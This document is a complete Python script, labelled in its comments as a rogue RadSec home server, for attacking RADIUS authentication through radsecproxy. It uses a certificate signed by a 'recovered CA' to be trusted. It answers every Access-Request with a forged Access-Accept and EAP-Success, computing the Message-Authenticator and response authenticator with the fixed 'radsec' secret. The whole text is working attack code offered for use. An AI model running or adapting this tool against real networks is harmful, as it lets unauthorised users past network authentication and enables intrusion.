#!/usr/bin/env python3
# Rogue RadSec home server: answers every Access-Request with Access-Accept.
# Cert is signed by the recovered CA so radsecproxy trusts it. Secret = "radsec" (RFC6614 fixed).
import hashlib, hmac, socket, ssl, struct, os

SECRET = b"radsec"
HERE = os.path.dirname(os.path.abspath(__file__))

def attrs(pkt):
    i, out = 20, []
    while i < len(pkt):
        t, l = pkt[i], pkt[i+1]
        if l < 2: break
        out.append((t, pkt[i+2:i+l])); i += l
    return out

def attr(t, v): return bytes([t, len(v) + 2]) + v

def recv_radius(conn):
    hdr = b""
    while len(hdr) < 4:
        c = conn.recv(4 - len(hdr))
        if not c: return None
        hdr += c
    length = struct.unpack(">H", hdr[2:4])[0]
    rest = b""
    while len(rest) < length - 4:
        c = conn.recv(length - 4 - len(rest))
        if not c: return None
        rest += c
    return hdr + rest

def accept(req):
    ident = req[1]; req_auth = req[4:20]
    proxy_state = b"".join(attr(33, v) for t, v in attrs(req) if t == 33)
    eap_id = 0
    for t, v in attrs(req):
        if t == 79 and len(v) >= 2: eap_id = v[1]; break
    # EAP-Success (code 3) if the request carried EAP, else bare accept
    body = b""
    if any(t == 79 for t, _ in attrs(req)):
        body += attr(79, bytes([3, eap_id, 0, 4]))
    body += proxy_state
    ma_zero = attr(80, b"\x00" * 16)
    length = 20 + len(body) + len(ma_zero)
    tmp = bytes([2, ident]) + struct.pack(">H", length) + req_auth + body + ma_zero
    ma = hmac.new(SECRET, tmp, hashlib.md5).digest()
    body += attr(80, ma)
    length = 20 + len(body)
    resp_auth = hashlib.md5(bytes([2, ident]) + struct.pack(">H", length) + req_auth + body + SECRET).digest()
    return bytes([2, ident]) + struct.pack(">H", length) + resp_auth + body

ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain(os.path.join(HERE, "server.crt"), os.path.join(HERE, "server.key"))
ctx.verify_mode = ssl.CERT_NONE   # accept radsecproxy's client cert without our own CA store

srv = socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
srv.bind(("0.0.0.0", 2083)); srv.listen(5)
print("[*] rogue RadSec home server listening on :2083", flush=True)
while True:
    raw, addr = srv.accept()
    print(f"[+] TLS connection from {addr}", flush=True)
    try:
        with ctx.wrap_socket(raw, server_side=True) as conn:
            while True:
                pkt = recv_radius(conn)
                if pkt is None: break
                print(f"    RADIUS code={pkt[0]} id={pkt[1]} -> Access-Accept", flush=True)
                if pkt[0] == 1:
                    conn.sendall(accept(pkt))
    except Exception as e:
        print("    conn error:", e, flush=True)
